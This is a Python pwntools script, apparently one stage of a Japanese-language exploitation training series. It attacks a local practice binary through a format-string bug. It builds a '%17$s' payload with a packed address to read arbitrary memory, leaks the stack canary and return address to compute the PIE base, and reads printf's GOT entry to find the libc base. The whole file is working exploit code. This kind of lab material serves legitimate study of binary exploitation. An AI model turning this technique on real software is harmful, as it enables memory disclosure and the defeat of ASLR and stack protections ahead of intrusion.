"""%s による任意読み出し（Lv19）。"""

from .common import *  # noqa: F401,F403

from . import marker as stage_marker

def main() -> bool:
    """%s で任意の場所を読む。

    printf の可変長引数は 9 個目からスタックから取られる。この題材では buf+64 が
    17 番目の引数なので、そこに読みたいアドレスを 8 バイト置けば `%17$s` が
    その場所の文字列（生バイト）を出してくれる。scanf("%s") は空白でしか切れないので、
    アドレスに含まれる NUL はそのまま置ける（0x09〜0x0d と 0x20 だけが禁じ手）。
    """
    elf = ELF("./hello_aarch64_fmt", checksec=False)
    libc = libc_elf()
    
    def read_at(io, addr):
        fmt = b"%17$s|"
        # 埋めは NUL にする。scanf は NUL を普通のバイトとして書くので、
        # printf 側は書式文字列の直後で止まり、余計な A やポインタが混ざらない。
        payload = fmt + b"\x00" * (64 - len(fmt)) + p64(addr)
        if not clean(payload):
            return None                      # アドレスに空白バイトが混じった
        io.sendline(payload)
        out = io.recvuntil(b"|", timeout=3)[:-1]
        io.recvline(timeout=1)               # putchar('\n') の分を捨てる
        return out if out else None

    for attempt in range(1, 16):
        io = process("./hello_aarch64_fmt")
        canary, ret = leak_fmt(io)
        if canary is None:
            io.close()
            continue
        pie = pie_from_ret(elf, ret)

        got_printf = pie + elf.got["printf"]
        raw = read_at(io, got_printf)
        if raw is None or len(raw) < 6:
            io.close()
            continue
        printf_addr = int.from_bytes(raw[:8].ljust(8, b"\x00"), "little")
        base_libc = printf_addr - libc.symbols["printf"]
        if base_libc & 0xFFF:
            io.close()
            continue

        # リークから出したベースを、プロセスの maps と突き合わせる（README の「検算」）。
        # maps が読めない環境（qemu で見えない等）ではスキップし、読めたときだけ照合する。
        mapped = libc_base(io.pid)
        if mapped is not None and mapped != base_libc:
            log.info(f"attempt {attempt}: maps の libc={mapped:#x} とリーク {base_libc:#x} が食い違う")
            io.close()
            continue

        magic = read_at(io, base_libc)        # libc の先頭は \x7fELF のはず
        if magic is None or not magic.startswith(b"\x7fELF"):
            # 2 回目の読みが噛み合わなかった（前の出力の取りこぼし等）。プロセスごとやり直す
            log.info(f"attempt {attempt}: libc 先頭が読めなかった（{magic[:4] if magic else None!r}）")
            io.close()
            continue
        log.success(f"pie={pie:#x} printf@got={got_printf:#x} -> {printf_addr:#x} "
                    f"libc={base_libc:#x} (attempt {attempt})")
        print(f"libc 先頭 4 バイト: {magic[:4]!r}")
        io.close()
        print(stage_marker(19))
        return True
    return False


def run() -> bool:
    return bool(main())
